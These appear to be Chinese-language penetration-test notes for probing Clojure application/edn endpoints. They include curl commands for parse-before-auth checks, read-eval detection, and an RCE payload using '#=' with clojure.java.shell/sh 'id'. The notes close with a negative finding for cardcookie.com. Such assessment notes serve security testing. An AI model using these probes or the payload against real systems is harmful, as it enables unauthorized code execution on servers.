探测步骤（application/edn 端点，先测是否存在解析先于鉴权）：
1) baseline 畸形体:  curl -X POST "$EP" -H 'Content-Type: application/edn' --data-binary 'x{y'
   - 500 + Jetty 默认错误页 → 解析先于鉴权成立（可继续）
   - 200 {:error :unauthorized} → 鉴权在前，EDN 分支不可达
2) read-eval 判据: --data-binary '#=(+ 1 2)'
   - "No dispatch macro for: =" → clojure.edn，无 RCE（本目标即此）
   - "EvalReader not allowed when *read-eval* is false." → clojure.core/read-string 且 read-eval 关闭
   - 200/其它业务响应 或 计时变化 → read-eval 开启，改用
     '#=(throw (java.lang.Exception. (str (clojure.java.shell/sh "id"))))'
     异常消息常被框架回显到 500 页面，可直接取命令输出
3) tag 面: '#inst "x"' / '#uuid "x"' / '#foo/bar 1' 观察是否加载自定义 reader（未知 tag 报 "No reader function for tag ..."）
4) Content-Type 差分: 同一 body 用 text/plain 与 application/json 各发一次，确认哪条分支解析、哪条先鉴权

负面结论：cardcookie.com 4 个 action 端点均在第 2 步落在 clojure.edn，无读阶段代码执行；异常页 HTML 转义、无堆栈/路径/版本，仅低危指纹泄露。